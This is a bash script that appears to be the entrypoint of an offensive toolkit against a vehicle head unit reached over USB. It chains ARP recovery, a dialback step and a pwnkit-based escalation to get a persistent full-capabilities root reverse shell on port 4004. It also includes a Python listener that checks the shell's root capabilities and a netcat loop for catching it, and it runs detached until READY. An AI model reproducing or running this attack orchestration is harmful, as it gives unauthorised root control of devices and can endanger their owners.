#!/bin/bash
# setup.sh — toolkit entrypoint. Fresh USB link -> standing FULL-CAPS root shell on :4004.
# Reuses ncm/ gcf/ pwnkit/. Makes NO HU edits (link + shell only).
#
# AUTONOMOUS BY DESIGN: once kicked off it runs the whole chain to a READY state on its own,
# never blocks the caller, bounds every step with a hard timeout, logs throughout, and records a
# single-word STATE you can poll. It will NOT sit waiting on nothing.
#
#   DETACH=1 bash setup.sh   # <-- RECOMMENDED: fork to background, return immediately, drive to READY
#   bash setup.sh            # foreground, same logging, drops into the shell at the end
#   STANDBY=1 bash setup.sh  # foreground but end at READY (don't open interactive shell)
#   WARM=1 / COLD=1          # skip / force the cold bootstrap chain
#
# Monitor:  tail -f $LOG     Status:  cat $STATE   (or bash status.sh)
# :2021 cost: 0 if a channel is already live; ~1 WARM; ~3-5 COLD.
set -u
KIT="$(cd "$(dirname "$0")" && pwd)"; . "$KIT/config.sh"
WARM="${WARM:-0}"; COLD="${COLD:-0}"; STANDBY="${STANDBY:-0}"
LOG="${LOG:-$HOME/mbtk_setup.log}"; STATE="${STATE:-$HOME/mbtk_state}"

# per-step hard timeouts (seconds) — nothing can hang forever
T_GADGET=60; T_PREFLIGHT=60; T_ARP=540; T_DIALBACK=150; T_FULLCAPS=300; T_CHANNEL=300

# --- fresh log per run (unless APPEND=1); detached child must NOT re-truncate ---
if [ "${_NOTEE:-0}" != "1" ] && [ "${APPEND:-0}" != "1" ]; then : > "$LOG" 2>/dev/null || true; fi

# --- self-detach: fork to background, hand the terminal back immediately ---
if [ "${DETACH:-0}" = "1" ]; then
  STANDBY=1 DETACH=0 _NOTEE=1 setsid bash "$KIT/setup.sh" >>"$LOG" 2>&1 </dev/null &
  echo "setup started detached (pid $!) — it will drive itself to READY."
  echo "  monitor:  tail -f $LOG"
  echo "  status :  cat $STATE    (STARTING|...|READY|FAILED:<step>)"
  exit 0
fi
# foreground: mirror everything to the log too (detached child already redirects to it)
if [ "${_NOTEE:-0}" != "1" ]; then exec > >(tee -a "$LOG") 2>&1; fi

ts(){ date '+%Y-%m-%d %H:%M:%S'; }
log(){ printf '%s | %s\n' "$(ts)" "$*"; }
state(){ echo "$1" > "$STATE"; log "STATE -> $1"; }
# run an external step under a hard timeout; args: <label> <state> <seconds> <cmd...>
step(){ local label="$1" st="$2" to="$3"; shift 3
  state "$st"; log ">>> $label (timeout ${to}s): $*"
  if timeout "$to" "$@"; then log "<<< $label OK"; return 0
  else local rc=$?; log "<<< $label FAILED rc=$rc"; return "$rc"; fi
}
fail(){ state "FAILED:$1"; log "!!! ABORT at $1"; exit 1; }

# free probe: is a FULL-CAPS root-channel shell already dialing :4004? (no :2021)
probe_rootchan(){
  local secs="${1:-12}"; sudo fuser -k "${PORT}/tcp" >/dev/null 2>&1; sleep 1
  SECS="$secs" PPORT="$PORT" python3 -I - <<'PY'
import socket,os,sys,time
secs=float(os.environ.get("SECS","12")); port=int(os.environ.get("PPORT","4004"))
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
try: s.bind(("0.0.0.0",port)); s.listen(1); s.settimeout(secs)
except Exception as e: print("bind-fail",e); sys.exit(2)
try: c,a=s.accept()
except Exception: sys.exit(1)
time.sleep(0.5); c.sendall(b"grep CapEff /proc/self/status\n"); time.sleep(1.5)
c.settimeout(2); buf=b""
try:
    while True:
        d=c.recv(4096)
        if not d: break
        buf+=d
except Exception: pass
t=buf.decode("utf-8","replace"); print(t.strip()[-200:]); c.close(); s.close()
sys.exit(0 if "3fffffffff" in t else 3)
PY
}

ready(){  # channel is up; record READY and (unless foreground-interactive) return
  state "READY"
  log "CHANNEL LIVE — full-caps root-channel dialing :$PORT. Connect any time: nc -l -p $PORT"
  log "teardown: touch /tmp/.fcstop (in a shell) or power-cycle the HU"
  sudo fuser -k "${PORT}/tcp" >/dev/null 2>&1
  if [ "$STANDBY" = "1" ]; then exit 0; fi
  log "(foreground) dropping into interactive shell — Ctrl-C to exit"
  while true; do echo "---- waiting for shell (redials ~5s; Ctrl-C to quit) ----"; nc -l -p "$PORT" || true; sleep 1; done
}

log "===== setup  HU=$HU PI=$PI port=$PORT  (WARM=$WARM COLD=$COLD STANDBY=$STANDBY) ====="
state "STARTING"

# 1. gadget
if ip -br addr show "$DEV" 2>/dev/null | grep -q "$PI"; then log "usb0 already up ($PI)"; state "GADGET_OK"
else step "gadget-up" "GADGET_UP" "$T_GADGET" sudo bash "$NCM/gadget-up.sh" || fail gadget; fi

# 2. link + preflight (preflight non-fatal; the :2021 gate decides)
step "preflight" "PREFLIGHT" "$T_PREFLIGHT" bash "$NCM/preflight.sh" || log "(preflight not fully READY — continuing to :2021 gate)"
state "LINK_CHECK"
if timeout 3 bash -c "echo > /dev/tcp/$HU/$GCF_PORT" 2>/dev/null; then log ":2021 reachable"
else log ":2021 refused -> arp-recover"; step "arp-recover" "ARP_RECOVER" "$T_ARP" sh "$NCM/arp-recover.sh" || fail link; fi

# 3. reuse a live channel (free)
state "PROBE"
if CAP=$(probe_rootchan 12); then log "live full-caps channel present: $(printf '%s' "$CAP" | tr '\n' ' ')"; ready; fi
log "no live channel -> bootstrapping"

# 4. bootstrap
if [ "$COLD" != "1" ]; then
  step "WARM run-channel" "WARM_CHANNEL" "$T_CHANNEL" bash "$PWN/run-channel.sh" || log "(WARM run-channel nonzero — verifying)"
  if CAP=$(probe_rootchan 15); then log "WARM success: $(printf '%s' "$CAP" | tr '\n' ' ')"; ready; fi
  log "WARM did not yield full caps -> COLD chain"
fi
step "COLD open-dialback"  "COLD_DIALBACK"  "$T_DIALBACK" bash "$GCF/open-dialback.sh"  || fail dialback
step "COLD run-fullcaps"   "COLD_FULLCAPS"  "$T_FULLCAPS" bash "$PWN/run-fullcaps.sh"   || fail fullcaps
step "COLD run-channel"    "COLD_CHANNEL"   "$T_CHANNEL"  bash "$PWN/run-channel.sh"    || log "(run-channel nonzero — verifying)"

# 5. verify + ready
state "VERIFY"
if CAP=$(probe_rootchan 15); then log "COLD success: $(printf '%s' "$CAP" | tr '\n' ' ')"; ready; fi
fail verify
